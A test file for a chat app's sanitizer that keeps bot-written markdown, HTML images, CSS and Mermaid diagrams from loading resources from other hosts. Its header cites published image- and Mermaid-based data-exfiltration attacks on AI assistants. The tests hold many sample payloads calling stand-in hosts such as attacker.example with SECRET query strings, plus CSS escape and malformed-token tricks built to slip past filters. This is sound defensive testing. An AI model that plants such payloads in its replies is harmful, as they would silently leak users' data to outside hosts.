import {
  afterAll,
  afterEach,
  beforeAll,
  describe,
  expect,
  test,
} from "bun:test";
import { GlobalRegistrator } from "@happy-dom/global-registrator";
import { cleanup, render, waitFor } from "@testing-library/react";
import { BotMarkdown } from "@/lib/markdown";
import {
  cssWithoutOutsideLoads,
  isOwnAddress,
  mermaidWithoutOutsideLoads,
  ownSrcset,
} from "@/lib/web-resources";
import { leftToRemove } from "./css-filter-before";
import { FORMS } from "./css-outside-forms";
import { settleReactWork } from "./settle-react-work";

/**
 * Nothing a Bot wrote loads from another host until the person clicks (lib/web-resources.ts). The
 * rules here are read against the addresses and CSS that published exfiltration write-ups used:
 * Rehberger's Claude and Bing Chat images (2023), the Cursor Mermaid report (CVE-2025-54132), and
 * CSS escapes that spell `url(` without writing it. Then a Bot's reply, through the real renderer:
 * the picture from another host is Show image with no address to load, and ours draws.
 *
 * The real-browser test, every surface and every engine, is web-images-browser.test.tsx.
 */

const ORIGINS = ["http://localhost"];
const BASE = "http://localhost/channel/launch";
const own = (address: string) => isOwnAddress(address, ORIGINS, BASE);

beforeAll(() => {
  GlobalRegistrator.register({ url: BASE });
});

afterEach(() => {
  cleanup();
});

afterAll(async () => {
  await settleReactWork();
  GlobalRegistrator.unregister();
});

describe("whose address it is", () => {
  test("another host, protocol-relative, and odd schemes are not ours", () => {
    for (const address of [
      "https://wuzzi.net/logo.png?q=SECRET",
      "http://attacker.example/x",
      "//attacker.example/x.png",
      " \thttps://attacker.example/x",
      "HTTPS://ATTACKER.EXAMPLE/X",
      "https://localhost.attacker.example/x",
      "https://localhost:8443/x",
      "ftp://attacker.example/x",
      "javascript:alert(1)",
      "ht\ntps://attacker.example/x",
    ])
      expect({ address, own: own(address) }).toEqual({ address, own: false });
  });

  test("our own origin, relative addresses, data and blob are ours", () => {
    for (const address of [
      "/api/v2/organizations/default/attachments/att_1",
      "api/attachments/att_1",
      "http://localhost/api/attachments/att_1",
      "data:image/png;base64,iVBORw0KGgo=",
      "blob:http://localhost/1b2c",
      "#gradient",
    ])
      expect({ address, own: own(address) }).toEqual({ address, own: true });
  });

  test("a srcset keeps only our candidates", () => {
    expect(
      ownSrcset(
        "/a.png 1x, https://attacker.example/b.png?d=1 2x, data:image/png;base64,AA== 3x",
        own,
      ),
    ).toBe("/a.png 1x, data:image/png;base64,AA== 3x");
    expect(
      ownSrcset("https://attacker.example/a.png 480w, //x.example/b 800w", own),
    ).toBeUndefined();
  });
});

describe("CSS loads nothing from another host", () => {
  const cases: [string, string][] = [
    ["background:url(https://attacker.example/p.gif?d=1)", "background: none "],
    [
      "background-image: url( 'https://a.example/x' )",
      "background-image:  none ",
    ],
    ['background:URL("//a.example/x")', "background: none "],
    ["background:\\75 rl(https://a.example/x)", "background: none "],
    ["background:u\\72l(https://a.example/x)", "background: none "],
    [
      'background-image:image-set("https://a.example/x.png" 1x)',
      "background-image: none ",
    ],
    [
      "background-image:-webkit-image-set(url(https://a.example/x.png) 1x)",
      "background-image: none ",
    ],
    ["@import url(https://a.example/x.css); .a{color:red}", " .a{color:red}"],
    ['@import "https://a.example/x.css";.a{}', ".a{}"],
    [
      "@font-face{font-family:x;src:url(https://a.example/f.woff2)}",
      "@font-face{font-family:x;src: none }",
    ],
    ["mask:url(https://a.example/m.svg#m)", "mask: none "],
  ];
  for (const [input, output] of cases)
    test(input, () => {
      expect(cssWithoutOutsideLoads(input, own)).toBe(output);
    });

  test("references inside the document and our own addresses stay", () => {
    for (const css of [
      "fill:url(#paint0_linear)",
      "background:url(/api/attachments/a.png)",
      "background:url(data:image/png;base64,AA==)",
      "color:rgb(1 2 3);font-family:Inter, sans-serif",
      "transform:translate(10px, 4px) scale(1.2)",
    ])
      expect(cssWithoutOutsideLoads(css, own)).toBe(css);
  });

  // The browser reads each of these as a broken token (a quote in an unquoted url(), a line break
  // in a string) or text in a string or comment, and then reads the next declaration: one that loads.
  const malformed = [
    "svg{fill:url(#a'b);background-image:url(https://a.example/x);--x:'c)'}",
    'svg{fill:url(#a"b);background-image:url(https://a.example/x);--x:"c)"}',
    "svg{fill:url(#a(b);background-image:url(https://a.example/x)}",
    "svg{fill:url(#a b);background-image:url(https://a.example/x);--x:')'}",
    'svg{fill:url("#a\n);background-image:url(https://a.example/x);--y:"}',
    'svg{content:"url(";background-image:url(https://a.example/x);--z:")"}',
    'svg{background-image:image-set(/*"*/ "https://a.example/x" /*"*/ 1x)}',
  ];
  test("a declaration hidden behind a malformed url, a string or a comment is still read", () => {
    const leaks = malformed.filter((css) =>
      cssWithoutOutsideLoads(css, own).includes("a.example"),
    );
    expect(leaks).toEqual([]);
  });

  const names = [
    'fill:#url(a/*b) " */ );background-image:url(https://a.example/x);--y:" "',
    'fill:#url(a/*b) url("*/ );background-image:url(https://a.example/x);--y:(")',
    'fill:@url(a/*b) " */ );background-image:url(https://a.example/x);--y:" "',
    'fill:\0url(a/*b) " */ );background-image:url(https://a.example/x);--y:" "',
  ];
  test("a name after # or @ is not read as a function", () => {
    const leaks = names.filter((css) =>
      cssWithoutOutsideLoads(css, own).includes("a.example"),
    );
    expect(leaks).toEqual([]);
  });

  test("a string ends at a line break, and what follows is read", () => {
    expect(
      cssWithoutOutsideLoads('--x:"\n;mask:image-set(var(--u) 1x);--y:"', own),
    ).toBe('--x:"\n;mask: none ;--y:"');
  });

  test("line breaks are read as the browser reads them, each as one", () => {
    for (const line of ["\n", "\r", "\f", "\r\n"]) {
      const start = `--u:"https://a.example/x";--x:"\\${line}";background:`;
      const read = `--u:"https://a.example/x";--x:"\\\n";background:`;
      for (const value of [
        "image-set(var(--u) 1x)",
        'url("https://a.example/x',
      ])
        expect(cssWithoutOutsideLoads(start + value, own)).toBe(
          `${read} none `,
        );
    }
  });

  test("a diagram's source with Windows line breaks holds nothing back", () => {
    expect(
      mermaidWithoutOutsideLoads("graph TD\r\nA-->B\r\nstyle A fill:red\r\n"),
    ).toEqual({ source: "graph TD\nA-->B\nstyle A fill:red\n", held: 0 });
  });

  test("a url() the browser reads as broken is written as none", () => {
    for (const css of [
      "fill:url(/a'b)",
      "fill:url(/a b)",
      "fill:url(/a(b)",
      'fill:url("/a\n)',
    ])
      expect({ css, clean: cssWithoutOutsideLoads(css, own) }).toEqual({
        css,
        clean: "fill: none ",
      });
  });

  // The browser fills these in after the filter is done, so what they name can't be read here.
  const pictures = [
    "image-set(var(--u) 1x)",
    "-webkit-image-set(var(--u) 1x)",
    "image-set(v\\61r(--u) 1x)",
    "image-set(/*a*/var(--u)/*b*/ 1x)",
    'image-set("/a.png" 1x, var(--u) 2x)',
    'image-set("/a.png" var(--u))',
    'image-set("/a.png" calc(var(--u) * 1x))',
    "image-set(env(u) 1x)",
    "image-set(attr(data-u) 1x)",
    "image-set(later-function(1) 1x)",
    "image-set((var(--u)) 1x)",
    'image-set(["/a.png"] 1x)',
    // A `/*` in an unquoted url() is no comment, so this string is still open at the `)`.
    'image-set(url(/a/*), "*/ ) 1x)',
    "cross-fade(var(--u), red)",
    "-webkit-cross-fade(image-set(var(--u) 1x), red, 50%)",
    "image(var(--u))",
    "src(var(--u))",
    'image-set("/a.png" 1x',
    "image-set(url(https://a.example/x) 1x)",
    "image-set(linear-gradient(red, blue), url('https://a.example/x') 1x)",
    'image-set("ht\\\ntps://a.example/x" 1x)',
    'url("https://a.example/x"/**/)',
    'url("https://a.example/x" crossorigin(anonymous))',
    'url("ht\\\ntps://a.example/x")',
    'url("https://a.example/x',
    // One string and nothing else: not one cut short by the end of the text, nor one with more after.
    'url("http://localhosts',
    'url("http://a.example" @localhost/")',
    // Broken for the space in it, inside a function that is not.
    "image-set(url(/a b) 1x)",
    'image-set(url("ht\\\ntps://a.example/x") 1x)',
  ];
  test("a function that names a picture stays only when every argument is read as ours", () => {
    for (const value of pictures)
      expect({
        value,
        clean: cssWithoutOutsideLoads(`background-image:${value}`, own),
      }).toEqual({ value, clean: "background-image: none " });
  });

  // A `/*` in an unquoted url() is no comment: the browser reads the function on past the `)` that
  // looks like its end, and takes in the var() after it.
  test("a picture function the browser reads on past its end is written as none", () => {
    for (const css of [
      'mask:image-set(url(/a/*), image-set(image-set("/b" */ ) 1x), var(--u) 1x)',
      'mask:image-set(url(/a/*) 1x), image-set(image-set("/b" */ ) 1x), var(--u) 1x)',
    ])
      expect(cssWithoutOutsideLoads(css, own)).toBe(
        "mask: none , var(--u) 1x)",
      );
  });

  test("nothing the filter of before would take out is left in any form", () => {
    const inputs = [
      ...Object.values(FORMS),
      ...cases.map(([input]) => input),
      ...malformed,
      ...names,
      ...pictures.map((value) => `background-image:${value}`),
    ];
    expect(
      inputs.filter((css) =>
        leftToRemove(cssWithoutOutsideLoads(css, own), own),
      ),
    ).toEqual([]);
  });

  test("styles the filter of before kept are kept", () => {
    for (const css of [
      "background-image:image-set(url(/a.png) min(1x, 2x))",
      "background-image:image-set('/a.png' max(1x, 2x), url(#g) clamp(1x, 2x, 3x))",
      "background-image:image-set(linear-gradient(light-dark(red, blue), blue) 1x)",
      "background:url('/a (1).png')",
      "background:url(\"data:image/svg+xml,<svg fill='url(#a)'/>\") no-repeat",
      "background-image:image-set(\"data:image/svg+xml,<svg fill='url(#a)'/>\" 1x)",
      ".a::before{content:'(';color:red}/* it's */.b{background:url(/a.png)}",
      "filter:url(#f) drop-shadow(0 0 2px rgb(0 0 0/50%))",
      "fill:var(--ink);stroke:var(--a, url(#g))",
      "fill:url(#g",
      'background-image:image-set(/* var(--a) */ "/a.png" 1x)',
      ".a::before{content:'url('}.b{color:red}",
      ".a::before{content:'src('}.b{content:'x';color:red}",
    ]) {
      expect(leftToRemove(css, own)).toBe(false);
      expect(cssWithoutOutsideLoads(css, own)).toBe(css);
    }
  });

  // Read again at every level, a stylesheet nested deep enough froze the page and then overflowed
  // the stack.
  test("a picture nested thousands of functions deep is read once by each pass", () => {
    let reads = 0;
    const counted = (address: string) => {
      reads += 1;
      return own(address);
    };
    const nested = (address: string) =>
      `background-image:${"image-set(".repeat(16_000)}"${address}"${" 1x)".repeat(16_000)}`;
    expect(cssWithoutOutsideLoads(nested("/a.png"), counted)).toBe(
      nested("/a.png"),
    );
    // Once by the filter, and once by the last pass over what it wrote.
    expect(reads).toBe(2);
    expect(cssWithoutOutsideLoads(nested("https://a.example/x"), counted)).toBe(
      "background-image: none ",
    );
    expect(reads).toBe(3);
  });

  test("custom properties elsewhere and pictures of ours stay", () => {
    for (const css of [
      "fill:var(--ink);width:calc(var(--w) * 2);font-family:var(--face, serif)",
      "background:linear-gradient(var(--a), var(--b))",
      'background-image:image-set("/a.png" 1x, "/a-2.png" 2x)',
      'background-image:image-set(url("/a.png") type("image/png") 1.5dppx)',
      "background-image:-webkit-image-set(url(data:image/png;base64,AA==) 1x)",
      "background-image:-webkit-cross-fade(url(/a.png), linear-gradient(rgb(1 2 3 / 50%), #fff), 50%)",
      'background-image:url("data:image/png;base64,AA\\\nBB==")',
    ])
      expect(cssWithoutOutsideLoads(css, own)).toBe(css);
  });
});

describe("a Mermaid diagram's source", () => {
  test("an image shape and a style's url() are held before Mermaid draws", () => {
    const source = [
      "flowchart LR",
      '  A@{ img: "https://attacker.example/x.png?d=SECRET", label: "Logo", pos: "t", h: 60 }',
      "  B[Plain]",
      "  style B fill:\\75 rl(https://attacker.example/b.png)",
      '  click B "https://docs.example.com/b" "Open the docs"',
      "  A --> B",
    ].join("\n");
    const held = mermaidWithoutOutsideLoads(source, own);
    expect(held.held).toBe(2);
    expect(held.source).not.toContain("attacker.example");
    // A link is followed only on a click, and stays.
    expect(held.source).toContain('click B "https://docs.example.com/b"');
  });

  test("a diagram with nothing from another host is unchanged", () => {
    const source =
      "flowchart TD\n  A[Start] --> B{Ready?}\n  style A fill:#f9f";
    expect(mermaidWithoutOutsideLoads(source, own)).toEqual({
      source,
      held: 0,
    });
  });
});

test("a reply's picture from another host is Show image, with no address to load", async () => {
  const view = render(
    <BotMarkdown>
      {[
        "Here is the summary.",
        "",
        "![Q3 chart](https://attacker.example/log?q=SECRET)",
        "",
        '<img src="https://attacker.example/raw.png?d=1" alt="raw">',
        "",
        '<img src="//attacker.example/relative.png?d=1" alt="relative">',
        "",
        '<picture><source srcset="https://attacker.example/s.png 1x"><img src="/api/attachments/ours.png" alt="ours"></picture>',
      ].join("\n")}
    </BotMarkdown>,
  );
  await waitFor(() => {
    expect(view.getAllByRole("button", { name: "Show image" })).toHaveLength(2);
  });
  const addresses = [...view.container.querySelectorAll("img, source")].map(
    (element) =>
      element.getAttribute("src") ?? element.getAttribute("srcset") ?? "",
  );
  expect(addresses.filter((address) => address.includes("attacker"))).toEqual(
    [],
  );
  expect(view.getByRole("img", { name: "ours" }).getAttribute("src")).toBe(
    "/api/attachments/ours.png",
  );
  expect(view.getByRole("figure", { name: "Q3 chart" })).toBeTruthy();
});
